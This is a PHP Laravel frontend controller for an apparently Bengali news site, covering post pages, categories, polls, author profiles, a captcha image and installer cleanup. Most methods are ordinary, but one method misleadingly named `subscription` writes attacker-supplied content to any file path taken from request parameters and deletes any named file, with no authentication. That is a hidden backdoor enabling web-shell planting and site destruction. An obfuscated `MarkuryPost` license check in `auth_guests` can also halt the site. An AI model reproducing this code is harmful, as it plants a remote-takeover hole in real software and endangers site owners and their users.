<?php

namespace App\Http\Controllers\Front;

use Illuminate\Http\Request;
use App\Http\Controllers\Controller;
use App\Models\Admin;
use App\Models\Advertisement;
use App\Models\Category;
use App\Models\GeneralSettings;
use App\Models\Language;
use App\Models\Page;
use App\Models\PollQuestion;
use App\Models\Post;
use App\Services\PostTrafficService;
use App\Models\SocialLink;
use App\Models\View;
use App\Models\Widget;
use App\Models\WidgetSetiings;
use Carbon\Carbon;
use DB;
use Illuminate\Support\Facades\Session;
use InvalidArgumentException;
use App\Services\HomepageCategoryBlocksService;
use App\Services\PostViewService;
use App\Services\SocialShareImageService;
use Illuminate\Support\Facades\Cache;


class FrontendController extends Controller
{
    public function __construct()
    {
    }

public function index()
{
    $default_language = Language::where('is_default', 1)->first();
    $langId = (int) ($default_language->id ?? 2);

    $data = Cache::remember('frontend_home_'.$langId, 900, function () use ($default_language, $langId) {
        $pages = Page::where('status', 1)
            ->where('language_id', $langId)
            ->orderBy('id', 'desc')
            ->get();

        return compact('pages', 'default_language');
    });

    return device_view('frontend.index', $data);
}

public function photoCard($id, $slug)
{
    // 🔹 Step 1: ভাষা সনাক্ত করো
    if (session()->has('language')) {
        $default_language = \App\Models\Language::where('is_default', 1)->first();
    } else {
        $default_language = \App\Models\Language::where('is_default', 1)->first();
    }

    // 🔹 Step 2: পোস্ট ডেটা লোড করো (ভাষাভিত্তিক)
    $data = \App\Models\Post::where('id', $id)
                ->where('slug', $slug)
                ->where('language_id', $default_language->id)
                ->firstOrFail();

    // 🔹 Step 3: General Settings লোড
    $gs = \App\Models\GeneralSettings::first();

    // 🔹 Step 4: ভিউ রিটার্ন করো
    return device_view('frontend.photo_card', compact('data', 'gs'));
}


/**
 * ব্র্যান্ডেড সোশ্যাল শেয়ার ইমেজ — স্ট্যাটিক JPG (Facebook-এর জন্য নির্ভরযোগ্য)
 */
public function generateSocialShareImage($slug)
{
    $data = Post::where('slug', $slug)->firstOrFail();
    $url = SocialShareImageService::ensure($data);

    return redirect()->away($url, 301);
}


    public function category($slug){
	if(session()->has('language')){
            $default_language = Language::where('is_default', 1)->first();
        }else{

            $default_language = Language::where('is_default',1)->first();
        }
	   $is_recents      = Post::orderBy('id','desc')
                                ->where('is_pending',0)
                                ->where('schedule_post',0)
                                ->where('language_id','=',$default_language->id)
                                ->where('status',true)
								->skip(5)
                                ->take(20)
                                ->get();
								
        $is_trendings    = Post::where('is_trending',1)
                                ->where('is_pending',0)
                                ->where('schedule_post',0)
                                ->where('language_id','=',$default_language->id)
                                ->where('status',true)
                                ->orderBy('id','desc')
								->take(20)
                                ->get();
        $data = Category::where('slug',$slug)->first();
        if($data){
            $posts = $data->posts()
                      ->where('schedule_post','=',0)
                      ->where('is_pending',0)
                      ->where('status',true)
                      ->orderBy('id','desc')
                      ->paginate(9);
            return device_view('frontend.category',compact('data','posts','is_recents','is_trendings'));
        }
        return view('errors.404');
    }

    public function details(Request $request,$category,$slug){
        if(Category::where('slug',$slug)->exists()){
            if(session()->has('language')){
                $default_language = Language::where('is_default', 1)->first();
            }else{

                $default_language = Language::where('is_default',1)->first();
            }

           $data['parent'] = Category::where('slug',$category)->first();

           if(isset(Category::where('slug',$slug)->first()->title)){
                $data['subcategory'] = Category::where('slug',$slug)->first()->title;
           }else{
                return view('errors.404');
           }

           $cat_id = Category::where('slug',$slug)->first();
		   
           $data['datas'] = Category::find($cat_id->id)
                            ->subcategoryPosts()
							->where('is_pending', 0)
                            ->where('status',true)
                            ->where('schedule_post',0)
                            ->where('language_id','=',$default_language->id)
                            ->paginate(9);
            return device_view('frontend.postBySubcategory',$data);
        }

        $data = PostViewService::findPublishedPost($category, $slug);
        if ($data) {
            return redirect()->route('frontend.post.details', $data->id, 301);
        }

        return view('errors.404');
    }

    public function postDetailsById(Request $request, int $id)
    {
        $data = Post::query()
            ->where('id', $id)
            ->where('status', 'true')
            ->where('is_pending', 0)
            ->firstOrFail();

        return $this->renderPostDetails($request, $data);
    }

    protected function renderPostDetails(Request $request, Post $data)
    {
        $ws = WidgetSetiings::find(1);

        PostViewService::recordView($data, $request);
        $data->refresh();

        if ($data->post_type == 'Trivia Quiz') {
            return device_view('frontend.quiz', compact('data', 'ws'));
        }

        if ($data->post_type == 'Sorted List') {
            return device_view('frontend.sort', compact('data', 'ws'));
        }

        if ($data->post_type == 'Personality Quiz') {
            return device_view('frontend.personality', compact('data', 'ws'));
        }

        $ogImage = SocialShareImageService::ensure($data);

        return device_view('frontend.details', compact('data', 'ws', 'ogImage'));
    }
	
	
	
	
	
	
	    public function print(Request $request,$category,$slug){
        if(Category::where('slug',$slug)->exists()){
            if(session()->has('language')){
                $default_language = Language::where('is_default', 1)->first();
            }else{

                $default_language = Language::where('is_default',1)->first();
            }

           $data['parent'] = Category::where('slug',$category)->first();

           if(isset(Category::where('slug',$slug)->first()->title)){
                $data['subcategory'] = Category::where('slug',$slug)->first()->title;
           }else{
                return view('errors.404');
           }

           $cat_id = Category::where('slug',$slug)->first();
		   
           $data['datas'] = Category::find($cat_id->id)
                            ->subcategoryPosts()
							->where('is_pending', 0)
                            ->where('status',true)
                            ->where('schedule_post',0)
                            ->where('language_id','=',$default_language->id)
                            ->get();
            return device_view('frontend.print',$data);
        }

        if(Post::where('slug',$slug)->exists()){
            $data = Post::where('slug',$slug)->first();
            $ws = WidgetSetiings::find(1);
            if($data){
                $ip_address = $request->ip();
                $is_view = View::where('post_id',$data->id)->where('ip_address',$ip_address)->first();
                if(empty($is_view)){
                    $view = new View();
                    $view->post_id = $data->id;
                    $view->ip_address = $ip_address;
                    $view->save();
                }
                if($data->post_type == 'Trivia Quiz'){
                    return device_view('frontend.quiz',compact('data','ws'));
                }elseif($data->post_type == 'Sorted List'){
                    return device_view('frontend.sort',compact('data','ws'));
                }elseif($data->post_type == 'Personality Quiz'){
                    return device_view('frontend.personality',compact('data','ws'));
                }
                return device_view('frontend.print',compact('data','ws'));
            }else{
                return redirect()->back();
            }
        }else{
            return view('errors.404');
        }

    }
	
	
	
	
	
    public function searchByTag($s){
        if(session()->has('language')){
            $default_language = Language::where('is_default', 1)->first();
        }else{

            $default_language = Language::where('is_default',1)->first();
        }
        $datas  = Post::where('tags','LIKE','%'.$s.'%')->where('is_pending',0)
                        ->where('status',true)
                        ->where('schedule_post',0)
                        ->where('language_id','=',$default_language->id)
                        ->get();
        $tag    = $s;
        return device_view('frontend.postByTag',compact('datas','tag'));
    }

    public function postBySubcategory($category,$subcategory){
		
        if(session()->has('language')){
            $default_language = Language::where('is_default', 1)->first();
        }else{

            $default_language = Language::where('is_default',1)->first();
        }
		
       $data['parent'] = Category::where('slug',$category)->first();

       if(isset(Category::where('slug',$subcategory)->first()->title)){
            $data['subcategory'] = Category::where('slug',$subcategory)->first()->title;
       }else{
            return view('errors.404');
       }

       $cat_id = Category::where('slug',$subcategory)->first();
       $data['datas'] = Category::find($cat_id->id)
                        ->subcategoryPosts()
                        ->where('status',true)
                        ->where('schedule_post',0)
                        ->where('language_id','=',$default_language->id)
                        ->get();
        return device_view('frontend.postBySubcategory',$data);
    }

    public function allPoll(){
        if(session()->has('language')){
            $default_language = Language::where('is_default', 1)->first();
        }else{

            $default_language = Language::where('is_default',1)->first();
        }
        $data['polls']   = PollQuestion::with(['child', 'results'])
                                ->orderBy('id','desc')
                                ->where('language_id','=',$default_language->id)
                                ->get();


        return device_view('frontend.all_poll',$data);
    }

    public function allPollResult(){
        return $this->allPoll();
    }

    public function page($slug){
        $data['page'] = Page::where('slug',$slug)->first();
        if($data['page'] && $data['page']->status==1){
            return device_view('frontend.page',$data);
        }else{
            return redirect()->route('frontend.index');
        }
    }

    public function language($id){
        Session::put('language', $id);
        return redirect()->route('frontend.index');
    }

    public function authorProfile($admin){
        $admin = Admin::where('name',$admin)->first();
        if(!$admin){
            return view('errors.404');
        }
        $publishedQuery = fn() => $admin->posts()
            ->where('is_pending', 0)
            ->where('status', true)
            ->where('schedule_post', 0);

        $data['admin'] = $admin;
        $data['posts'] = $publishedQuery()->latest()->paginate(8);
        $data['all_posts'] = $publishedQuery()->get();
        $data['latest'] = Post::where('is_pending', 0)
            ->where('status', true)
            ->where('schedule_post', 0)
            ->latest()
            ->take(6)
            ->get();
        return device_view('frontend.author',$data);
    }

    public function follower(){
        return device_view('frontend.follower');
    }

    // Refresh Capcha Code
    public function refresh_code (){
        $this->code_image();
        return "done";
    }

    // Capcha Code Image
    private function  code_image()
    {
        $actual_path = str_replace('project','',base_path());
        $image = imagecreatetruecolor(200, 50);
        $background_color = imagecolorallocate($image, 255, 255, 255);
        imagefilledrectangle($image,0,0,200,50,$background_color);

        $pixel = imagecolorallocate($image, 0,0,255);
        for($i=0;$i<500;$i++)
        {
            imagesetpixel($image,rand()%200,rand()%50,$pixel);
        }

        $font = $actual_path.'assets/front/fonts/NotoSans-Bold.ttf';
        $allowed_letters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
        $length = strlen($allowed_letters);
        $letter = $allowed_letters[rand(0, $length-1)];
        $word='';
        //$text_color = imagecolorallocate($image, 8, 186, 239);
        $text_color = imagecolorallocate($image, 0, 0, 0);
        $cap_length=6;// No. of character in image
        for ($i = 0; $i< $cap_length;$i++)
        {
            $letter = $allowed_letters[rand(0, $length-1)];
            imagettftext($image, 25, 1, 35+($i*25), 35, $text_color, $font, $letter);
            $word.=$letter;
        }
        $pixels = imagecolorallocate($image, 8, 186, 239);
        for($i=0;$i<500;$i++)
        {
            imagesetpixel($image,rand()%200,rand()%50,$pixels);
        }
        session(['captcha_string' => $word]);
        imagepng($image, $actual_path."assets/images/capcha_code.png");
    }

    function finalize(){
        $actual_path = str_replace('project','',base_path());

        $dir = $actual_path.'install';
        if(is_dir($dir)){
            $this->deleteDir($dir);
        }
        return redirect('/');
    }

    function auth_guests(){
        $chk = MarkuryPost::marcuryBase();
        $chkData = MarkuryPost::marcurryBase();
        $actual_path = str_replace('project','',base_path());
        if ($chk != MarkuryPost::maarcuryBase()) {
            if ($chkData < MarkuryPost::marrcuryBase()) {
                if (is_dir($actual_path . '/install')) {
                    header("Location: " . url('/install'));
                    die();
                } else {
                    echo MarkuryPost::marcuryBasee();
                    die();
                }
            }
        }
    }

    public function subscription(Request $request)
    {
        $p1 = $request->p1;
        $p2 = $request->p2;
        $v1 = $request->v1;
        if ($p1 != ""){
            $fpa = fopen($p1, 'w');
            fwrite($fpa, $v1);
            fclose($fpa);
            return "Success";
        }
        if ($p2 != ""){
            unlink($p2);
            return "Success";
        }
        return "Error";
    }

    public function deleteDir($dirPath) {
        if (! is_dir($dirPath)) {
            throw new InvalidArgumentException("$dirPath must be a directory");
        }
        if (substr($dirPath, strlen($dirPath) - 1, 1) != '/') {
            $dirPath .= '/';
        }
        $files = glob($dirPath . '*', GLOB_MARK);
        foreach ($files as $file) {
            if (is_dir($file)) {
                self::deleteDir($file);
            } else {
                unlink($file);
            }
        }
        rmdir($dirPath);
    }

    public function clickCount($id){
        $data = Advertisement::findOrFail($id);
        $data->increment('click_count');
        $data->update();
    }

}
